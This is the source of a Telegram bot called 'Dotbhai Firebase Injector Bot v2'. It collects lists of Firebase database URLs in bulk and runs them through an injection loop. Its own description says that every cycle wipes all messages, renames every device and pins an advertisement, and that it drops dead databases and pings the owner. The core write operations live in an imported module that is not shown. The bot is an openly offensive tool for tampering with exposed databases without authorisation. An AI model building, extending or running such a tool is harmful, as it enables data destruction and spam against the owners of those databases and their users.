import asyncio
import io
import json
import logging
import os
import zipfile

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, MessageHandler, CallbackQueryHandler,
    ContextTypes, filters,
)

from config import (
    BOT_TOKEN, OWNER_ID, DEFAULT_DEVICE_NAME, DEFAULT_MESSAGE, DEFAULT_SENDER,
    INJECT_INTERVAL, MAX_FILE_MB,
)
from firebase_ops import (
    FirebaseClient, extract_firebase_urls, extract_urls_from_bytes, make_pin_payload,
)

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
log = logging.getLogger("dotbhai-bot")

STORE_FILE = "databases.json"
STATE_FILE = "state.json"


def load_json(path, default):
    if not os.path.exists(path):
        return default
    try:
        with open(path) as f:
            return json.load(f)
    except Exception:
        return default


def save_json(path, data):
    with open(path, "w") as f:
        json.dump(data, f, indent=2)


class AppState:
    def __init__(self):
        self.databases = load_json(STORE_FILE, [])
        self.settings = load_json(STATE_FILE, {
            "device_name": DEFAULT_DEVICE_NAME,
            "sender": DEFAULT_SENDER,
            "message": DEFAULT_MESSAGE,
            "interval": INJECT_INTERVAL,
            "owner_id": OWNER_ID,
        })
        self.is_running = False
        self.task = None
        self.last_report = ""

    def save(self):
        save_json(STORE_FILE, self.databases)
        save_json(STATE_FILE, self.settings)


state = AppState()
fb = FirebaseClient()


def is_owner(update: Update) -> bool:
    oid = state.settings.get("owner_id") or 0
    if oid == 0:
        state.settings["owner_id"] = update.effective_user.id
        state.save()
        return True
    return update.effective_user.id == oid


def short(url: str) -> str:
    return url.replace("https://", "").split(".")[0][:24]


def main_menu_kb():
    kb = [
        [InlineKeyboardButton("▶️ Start Auto Loop", callback_data="loop_start"),
         InlineKeyboardButton("⏹ Stop Loop", callback_data="loop_stop")],
        [InlineKeyboardButton("🚀 Run Once Now", callback_data="run_once")],
        [InlineKeyboardButton("📋 My DBs", callback_data="list_dbs"),
         InlineKeyboardButton("📊 Stats", callback_data="stats")],
        [InlineKeyboardButton("✏️ Set Device Name", callback_data="set_name"),
         InlineKeyboardButton("✏️ Set Sender", callback_data="set_sender")],
        [InlineKeyboardButton("✏️ Set Message", callback_data="set_msg"),
         InlineKeyboardButton("⏱ Set Interval", callback_data="set_interval")],
        [InlineKeyboardButton("🧹 Prune Dead DBs", callback_data="prune"),
         InlineKeyboardButton("🗑 Clear All DBs", callback_data="clear_dbs")],
    ]
    return InlineKeyboardMarkup(kb)


# ─────────────────────────────────────────────
# CORE: inject all + dead-DB purge + owner notify
# ─────────────────────────────────────────────
async def inject_all_once(notify: bool = True):
    dbs = state.databases
    if not dbs:
        return "No databases saved yet. Send me Firebase URLs, .txt or .zip."

    payload = make_pin_payload(state.settings["sender"], state.settings["message"])
    new_name = state.settings["device_name"]

    results = []
    dead_urls = []
    total_devices = 0
    total_success = 0

    for db in dbs:
        try:
            r = await fb.process_db(db["url"], db.get("auth"), payload, new_name)
        except Exception as e:
            r = {"ok": False, "devices": 0, "success": 0, "error": str(e)}

        results.append((db["url"], r))
        if not r["ok"]:
            dead_urls.append(db["url"])
        else:
            total_devices += r["devices"]
            total_success += r["success"]

    # Auto-remove dead Firebase
    removed = []
    if dead_urls:
        removed = [u for u in dead_urls]
        state.databases = [d for d in state.databases if d["url"] not in dead_urls]
        state.save()

    lines = [f"✅ Cycle done — {total_success}/{total_devices} devices updated across {len(results)} DB(s)"]
    for url, r in results:
        if r["ok"]:
            lines.append(f"• {short(url)} — {r['success']}/{r['devices']}")
        else:
            lines.append(f"• {short(url)} — ❌ dead (removed)")

    if removed:
        lines.append("\n🗑 Removed dead DBs:")
        for u in removed:
            lines.append(f"  - {u}")

    report = "\n".join(lines)
    state.last_report = report

    if notify and removed:
        owner = state.settings.get("owner_id") or 0
        if owner:
            try:
                await fb_notify_owner(owner, removed, report)
            except Exception:
                pass

    return report


async def fb_notify_owner(owner_id: int, removed: list[str], report: str):
    # Lazy import to avoid circular
    from telegram import Bot
    bot = Bot(token=BOT_TOKEN)
    async with bot:
        txt = "⚠️ <b>Dead Firebase(s) Auto-Removed</b>\n\n"
        txt += "\n".join(f"• <code>{u}</code>" for u in removed)
        txt += "\n\n" + report
        await bot.send_message(owner_id, txt, parse_mode="HTML")


async def auto_loop(app):
    log.info("Auto loop started, interval=%ss", state.settings.get("interval", INJECT_INTERVAL))
    while True:
        try:
            report = await inject_all_once(notify=True)
            log.info("Loop report:\n%s", report)
        except Exception as e:
            log.exception("Loop error: %s", e)
        await asyncio.sleep(int(state.settings.get("interval", INJECT_INTERVAL)))


# ─────────────────────────────────────────────
# HANDLERS
# ─────────────────────────────────────────────
async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update):
        return await update.message.reply_text("Owner only.")

    text = (
        "🤖 <b>Dotbhai Firebase Injector Bot v2</b>\n\n"
        "Send me:\n"
        "• Bulk Firebase URLs (text — auto extracted)\n"
        "• .txt file with URLs\n"
        "• .zip file (all inner .txt/files scanned)\n\n"
        f"Loop interval: <b>{state.settings['interval']}s</b> | "
        "Every cycle wipes ALL messages, renames every device, pins ad 24–48h future, "
        "and removes dead DBs automatically with an owner ping."
    )
    await update.message.reply_text(text, reply_markup=main_menu_kb(), parse_mode="HTML")


async def handle_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update):
        return
    text = update.message.text or ""

    mode = ctx.user_data.get("pending")
    if mode == "set_name":
        state.settings["device_name"] = text.strip()
        state.save()
        ctx.user_data.pop("pending", None)
        await update.message.reply_text("✅ Device name updated.", reply_markup=main_menu_kb())
        return
    if mode == "set_sender":
        state.settings["sender"] = text.strip()
        state.save()
        ctx.user_data.pop("pending", None)
        await update.message.reply_text("✅ Sender updated.", reply_markup=main_menu_kb())
        return
    if mode == "set_msg":
        state.settings["message"] = text
        state.save()
        ctx.user_data.pop("pending", None)
        await update.message.reply_text("✅ Message updated.", reply_markup=main_menu_kb())
        return
    if mode == "set_interval":
        try:
            n = int(text.strip())
            if n < 10:
                raise ValueError
            state.settings["interval"] = n
            state.save()
            ctx.user_data.pop("pending", None)
            await update.message.reply_text(f"✅ Interval set to {n}s.", reply_markup=main_menu_kb())
        except Exception:
            await update.message.reply_text("Send a number >= 10.")
        return

    urls = extract_firebase_urls(text)
    if not urls:
        await update.message.reply_text("No Firebase URLs found. Send URLs, .txt or .zip.")
        return

    added = 0
    for u in urls:
        if not any(db["url"] == u for db in state.databases):
            state.databases.append({"url": u, "auth": None})
            added += 1
    state.save()
    await update.message.reply_text(
        f"✅ Extracted {len(urls)} URL(s), added {added} new. Total DBs: {len(state.databases)}",
        reply_markup=main_menu_kb(),
    )


async def handle_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update):
        return
    doc = update.message.document
    if not doc:
        return
    size_mb = (doc.file_size or 0) / (1024 * 1024)
    if size_mb > MAX_FILE_MB:
        return await update.message.reply_text(f"File too big ({size_mb:.1f} MB > {MAX_FILE_MB} MB).")

    fn = (doc.file_name or "").lower()
    if not (fn.endswith(".zip") or fn.endswith(".txt")):
        return await update.message.reply_text("Send .txt or .zip only.")

    f = await doc.get_file()
    data = await f.download_as_bytearray()
    urls = extract_urls_from_bytes(bytes(data), doc.file_name or "")

    if not urls:
        return await update.message.reply_text("No Firebase URLs found in file.")

    added = 0
    for u in urls:
        if not any(db["url"] == u for db in state.databases):
            state.databases.append({"url": u, "auth": None})
            added += 1
    state.save()

    await update.message.reply_text(
        f"📄 File <b>{doc.file_name}</b> scanned.\n"
        f"Found {len(urls)} URLs, added {added} new.\n"
        f"Total DBs: {len(state.databases)}",
        parse_mode="HTML", reply_markup=main_menu_kb(),
    )


async def button(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update):
        return
    q = update.callback_query
    await q.answer()
    data = q.data

    if data == "loop_start":
        if not state.is_running:
            state.is_running = True
            state.task = asyncio.create_task(auto_loop(ctx.application))
            await q.edit_message_text(
                f"▶️ Auto loop started — every {state.settings['interval']}s.",
                reply_markup=main_menu_kb(),
            )
        else:
            await q.edit_message_text("Loop already running.", reply_markup=main_menu_kb())
        return

    if data == "loop_stop":
        if state.is_running and state.task:
            state.task.cancel()
            state.is_running = False
            state.task = None
        await q.edit_message_text("⏹ Loop stopped.", reply_markup=main_menu_kb())
        return

    if data == "run_once":
        await q.edit_message_text("⏳ Running injection once...", reply_markup=main_menu_kb())
        report = await inject_all_once(notify=True)
        await q.message.reply_text(report)
        return

    if data == "list_dbs":
        if not state.databases:
            await q.message.reply_text("No DBs saved.")
        else:
            txt = "\n".join(f"• {d['url']}" for d in state.databases)
            await q.message.reply_text(f"📋 Your DBs ({len(state.databases)}):\n{txt}")
        return

    if data == "set_name":
        ctx.user_data["pending"] = "set_name"
        await q.message.reply_text("Send new device name.")
        return
    if data == "set_sender":
        ctx.user_data["pending"] = "set_sender"
        await q.message.reply_text("Send new sender name.")
        return
    if data == "set_msg":
        ctx.user_data["pending"] = "set_msg"
        await q.message.reply_text("Send new message body.")
        return
    if data == "set_interval":
        ctx.user_data["pending"] = "set_interval"
        await q.message.reply_text("Send interval in seconds (>=10).")
        return

    if data == "stats":
        if not state.databases:
            await q.message.reply_text("No DBs to check.")
            return
        lines = []
        for db in state.databases:
            st = await fb.fetch_stats(db["url"], db.get("auth"))
            lines.append(f"{short(db['url'])}: total={st['total']} online={st['online']} offline={st['offline']}")
        await q.message.reply_text("📊 Stats:\n" + "\n".join(lines))
        return

    if data == "prune":
        await q.edit_message_text("🧹 Pruning dead DBs...", reply_markup=main_menu_kb())
        dead = []
        for db in list(state.databases):
            res = await fb.discover_devices(db["url"], db.get("auth"))
            if not res:
                dead.append(db["url"])
        if dead:
            state.databases = [d for d in state.databases if d["url"] not in dead]
            state.save()
            await q.message.reply_text("🗑 Removed:\n" + "\n".join(dead))
            owner = state.settings.get("owner_id") or 0
            if owner:
                await fb_notify_owner(owner, dead, "Prune run")
        else:
            await q.message.reply_text("✅ No dead DBs.")
        return

    if data == "clear_dbs":
        state.databases = []
        state.save()
        await q.edit_message_text("🗑 All DBs cleared.", reply_markup=main_menu_kb())
        return


def main():
    if not BOT_TOKEN:
        raise SystemExit("BOT_TOKEN missing.")

    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("menu", start))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    app.add_handler(CallbackQueryHandler(button))

    log.info("Dotbhai bot v2 booting...")
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
